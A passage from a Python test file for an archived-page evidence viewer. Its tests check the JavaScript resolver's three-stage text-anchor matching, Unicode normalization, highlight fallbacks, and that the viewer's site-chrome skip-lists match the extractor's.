    Structural, and deliberately so -- this file cannot run JavaScript. It
    pins that the stages are all still present and still in the documented
    sequence, which is what a well-meaning simplification removes first.
    """
    js = resolver_block(viewer_html)
    one = js.index("Stage 1: prefix + exact + suffix")
    two = js.index("Stage 2: exact alone")
    three = js.index("Stage 3: the longest leading slice")
    assert one < two < three

    # ...and each stage's actual mechanism, not just its comment.
    assert "page.indexOf(pre + exact + suf)" in js
    assert "occurrences(page, exact)" in js
    assert "longestPrefixPresent(page, exact)" in js
    assert "Math.abs(hits[i] - want) < Math.abs(best - want)" in js, \
        "stage 2 must choose the occurrence nearest `start`"
    assert "stage: 1" in js and "stage: 2" in js and "stage: 3" in js


def test_the_js_normalizer_implements_the_whole_contract(viewer_html: str) -> None:
    js = resolver_block(viewer_html)
    assert "function normalizeText" in js
    assert '.normalize("NFC")' in js
    assert ".trim" not in js, "trimming is done by the pending-space logic"
    # Case folding would make a claim about "US" anchor to the word "us".
    assert "toLowerCase" not in js and "toUpperCase" not in js
    assert "localeCompare" not in js


def test_the_js_never_wraps_the_match_in_an_element(viewer_html: str) -> None:
    """The archived page has to render as it was served."""
    js = resolver_block(viewer_html) + ui_block(viewer_html)
    assert "surroundContents" not in js
    assert "createElement(\"mark\")" not in js
    assert "splitText" not in js
    assert "CSS.highlights" in js and "Highlight(range)" in js


def test_the_js_has_a_fallback_for_browsers_without_the_highlight_api(
    viewer_html: str
) -> None:
    ui = ui_block(viewer_html)
    assert "win.Highlight" in ui
    assert "Precise highlighting is unavailable" in ui
    assert "evidence-viewer-outline" in ui
    assert "scrollIntoView" in ui or "scrollTo" in ui


def test_the_js_centres_the_match(viewer_html: str) -> None:
    assert "innerHeight / 2" in ui_block(viewer_html)


def test_the_js_reports_a_resolver_failure_as_a_failure(viewer_html: str) -> None:
    """The one rule that matters more than any feature here."""
    ui = ui_block(viewer_html)
    assert "Could not locate this passage" in ui
    assert "Nothing is highlighted rather" in ui


def test_the_js_says_so_when_it_cannot_read_the_frame(viewer_html: str) -> None:
    """If the srcdoc origin assumption ever fails, the viewer must admit it
    rather than show an unhighlighted page as though it had resolved."""
    assert "will not let the viewer read the archived frame" in ui_block(viewer_html)


# --------------------------------------------------------------------------
# Site-chrome parity: the two skip-lists cannot be allowed to drift
# --------------------------------------------------------------------------


def _archive_skip_lists() -> tuple[set[str], set[str]]:
    """Read the tag and role lists out of `archive.html_to_text` itself.

    By AST, rather than by restating them here. `archive.py` keeps them inline
    and is a frozen contract, so this is the only way to compare the two sides
    without writing the answer down twice -- and writing it down twice is the
    failure this test exists to catch.
    """
    tree = ast.parse(textwrap.dedent(inspect.getsource(archive.html_to_text)))
    tags: set[str] = set()
    roles: set[str] = set()
    for node in ast.walk(tree):
        if not isinstance(node, ast.For):
            continue
        if not isinstance(node.iter, (ast.Tuple, ast.List)):
            continue
        values = {e.value for e in node.iter.elts
                  if isinstance(e, ast.Constant) and isinstance(e.value, str)}
        target = node.target.id if isinstance(node.target, ast.Name) else ""
        if target == "tag":
            tags |= values
        elif target == "role":
            roles |= values
    assert tags and roles, "could not read the skip-lists out of archive.py"
    return tags, roles


def test_the_viewer_skips_exactly_the_tags_the_extractor_decomposes() -> None:
    tags, _ = _archive_skip_lists()
    assert set(CHROME_TAGS) == tags, (
        "archive.html_to_text and viewer.CHROME_TAGS disagree. A page's "
        "headline is usually also in its breadcrumb: if one side strips nav "
        "and the other does not, the recorded prefix will not match, "
        "resolution falls through to the quote-alone stage, and the viewer "
        "highlights the breadcrumb while looking certain about it."
    )


def test_the_viewer_skips_exactly_the_roles_the_extractor_decomposes() -> None:
    _, roles = _archive_skip_lists()
    assert set(CHROME_ROLES) == roles


def test_the_generated_selector_covers_every_skipped_subtree(
    viewer_html: str
) -> None:
    js = resolver_block(viewer_html)
    m = re.search(r"const SKIP_SELECTOR = (\".*?\");", js)
    assert m
    selector = json.loads(m.group(1))
    tags, roles = _archive_skip_lists()
    for tag in tags:
        assert re.search(rf"(^|[,\s]){re.escape(tag)}($|[,\s])", selector), tag
    for role in roles:
        assert f'[role="{role}"]' in selector
    assert "closest(SKIP_SELECTOR)" in js


def test_chrome_stripping_is_what_keeps_the_highlight_off_the_breadcrumb(
) -> None:
    """The failure the two skip-lists exist to prevent, demonstrated.

    `PAGE_ONE`'s title sits in a breadcrumb, a complementary aside, a footer
    and the `h1`. With chrome stripped there is exactly one occurrence, the
    heading, and the anchor's prefix is the content that really precedes it.

    Read the same page with chrome left in and every step goes wrong in turn:
    four occurrences, the recorded prefix no longer sits in front of the
    heading, stage 1 misses, stage 2 picks the occurrence nearest `start` --
    and that is the breadcrumb, not the heading. No error is raised anywhere
    along the way, which is the whole problem.
    """
    title = "Bank Rate held at 4%"

    stripped = html_to_text(PAGE_ONE)
    assert normalize(stripped).count(title) == 1
    anchor = build_anchor(stripped, title)
    assert anchor is not None and anchor.unique is True
    assert anchor.prefix, "the fixture needs content ahead of the heading"
    assert resolve(stripped, anchor) == (anchor.start, anchor.end)

    with_chrome = re.sub(r"<(script|style)\b[^>]*>.*?</\1>", " ", PAGE_ONE, flags=re.S)
    with_chrome = re.sub(r"<[^>]+>", " ", with_chrome)
    page = normalize(with_chrome)
    hits = [m.start() for m in re.finditer(re.escape(title), page)]
    assert len(hits) == 4
    assert (anchor.prefix + anchor.exact) not in page, "stage 1 cannot match"

    landed = resolve(with_chrome, anchor)
    assert landed is not None
    assert landed[0] == hits[0], "stage 2 lands on the breadcrumb"
    assert landed[0] < hits[1], "...which is not the heading"
    assert "Home" in page[max(0, landed[0] - 8):landed[0]], \
        "the highlighted occurrence is the crumb after the Home link"


# --------------------------------------------------------------------------
# Generated-constant plumbing
# --------------------------------------------------------------------------


def test_skip_selector_is_a_single_css_selector() -> None:
    selector = viewer.skip_selector()
    assert selector.count(",") == len(CHROME_TAGS) + len(CHROME_ROLES) - 1
    assert "[role=" in selector


def test_whitespace_class_is_a_usable_character_class() -> None:
    cls = viewer.whitespace_class()
    assert cls.startswith("[") and cls.endswith("]")
    pattern = re.compile(cls)
    assert pattern.fullmatch(" ") and pattern.fullmatch("\u00a0")
    assert pattern.fullmatch("\u0085"), "Python's \\s matches NEL; JS's does not"
    assert not pattern.fullmatch("a")


def test_render_is_pure_enough_to_be_called_twice(tmp_path: Path) -> None:
    data = collect(make_run(tmp_path))
    assert render(data) == render(data)


# --------------------------------------------------------------------------
# Against real archived evidence, when a run happens to be present
# --------------------------------------------------------------------------

_DEMO: Final[Path] = Path(__file__).resolve().parents[1] / "runs" / "evidence-demo"


@pytest.mark.skipif(not (_DEMO / "evidence" / "index.json").exists(),
                    reason="runs/ is not committed; this run is local only")
def test_a_real_run_generates_and_every_anchor_still_resolves(
    tmp_path: Path
) -> None:
    """The Python half, end to end, on pages fetched from a live site.

    Does not exercise the JavaScript -- nothing here can -- but it does check
    that `collect` reads a real index, that every real anchor still resolves
    against the current extractor, and that no archived page smuggles a script
    into the generated file.
    """
    out = build(_DEMO, out=tmp_path / "v.html")
    html = out.read_text(encoding="utf-8")
    d = data_block(html)
    assert d["rows"] and d["pages"]
    assert html.lower().count("<script") == 3

    index = json.loads((_DEMO / "evidence" / "index.json").read_text())
    pages = {p["id"]: p for p in index["pages"]}
    checked = 0
    for entry in index["findings"]:
        pid = entry.get("page_id")
        if not pid or not entry.get("anchors"):
            continue
        text = html_to_text(
            (_DEMO / pages[pid]["path"]).read_text(encoding="utf-8", errors="replace"))
        for payload in entry["anchors"].values():
            from crawler.anchor import TextAnchor
            anchor = TextAnchor.from_dict(payload)
            assert resolve(text, anchor) == (anchor.start, anchor.end)
            checked += 1
    assert checked > 0
